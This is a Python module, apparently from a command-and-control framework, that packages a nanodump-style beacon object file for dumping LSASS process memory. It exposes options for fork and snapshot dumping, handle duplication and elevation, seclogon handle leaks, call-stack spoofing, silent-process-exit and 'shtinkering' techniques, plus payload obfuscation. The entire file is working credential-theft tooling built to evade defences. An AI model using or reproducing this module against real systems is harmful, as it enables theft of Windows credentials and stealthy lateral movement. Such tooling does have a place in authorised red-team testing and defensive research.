import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:

        pid = int(context.params.get("pid", "0") or "0")
        dump_path = context.params.get("write", "")
        write_file = 1 if dump_path else 0
        chunk_size = int(context.params.get("chunksize", "0") or "0")
        use_valid_sig = 1 if context.params.get("valid") else 0
        fork = 1 if context.params.get("fork") else 0
        snapshot = 1 if context.params.get("snapshot") else 0
        dup = 1 if context.params.get("duplicate") else 0
        elevate_handle = 1 if context.params.get("elevate-handle") else 0
        duplicate_elevate = 1 if context.params.get("duplicate-elevate") else 0
        get_pid = 1 if context.params.get("getpid") else 0
        use_seclogon_leak_local = 1 if context.params.get("seclogon-leak-local") else 0
        seclogon_leak_remote_binary = context.params.get("seclogon-leak-remote", "")
        use_seclogon_leak_remote = 1 if seclogon_leak_remote_binary else 0
        use_seclogon_duplicate = 1 if context.params.get("seclogon-duplicate") else 0
        spoof_callstack = 1 if context.params.get("spoof-callstack") else 0
        silent_process_exit = context.params.get("silent-process-exit", "")
        use_silent_process_exit = 1 if silent_process_exit else 0
        use_lsass_shtinkering = 1 if context.params.get("shtinkering") else 0

        bof_data = context.read_source_bytes(context.module.bof.x64)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        # Pack arguments matching CNA bof_pack order: iziiiiiiiiiiiziiizi
        packer = Packer()
        packer.addint(pid)  # i - pid
        packer.addstr(dump_path)  # z - dump_path
        packer.addint(write_file)  # i - write_file
        packer.addint(chunk_size)  # i - chunk_size
        packer.addint(use_valid_sig)  # i - use_valid_sig
        packer.addint(fork)  # i - fork
        packer.addint(snapshot)  # i - snapshot
        packer.addint(dup)  # i - dup (duplicate)
        packer.addint(elevate_handle)  # i - elevate_handle
        packer.addint(duplicate_elevate)  # i - duplicate_elevate
        packer.addint(get_pid)  # i - get_pid
        packer.addint(use_seclogon_leak_local)  # i - use_seclogon_leak_local
        packer.addint(use_seclogon_leak_remote)  # i - use_seclogon_leak_remote
        packer.addstr(seclogon_leak_remote_binary)  # z - seclogon_leak_remote_binary
        packer.addint(use_seclogon_duplicate)  # i - use_seclogon_duplicate
        packer.addint(spoof_callstack)  # i - spoof_callstack
        packer.addint(use_silent_process_exit)  # i - use_silent_process_exit
        packer.addstr(silent_process_exit)  # z - silent_process_exit
        packer.addint(use_lsass_shtinkering)  # i - use_lsass_shtinkering

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
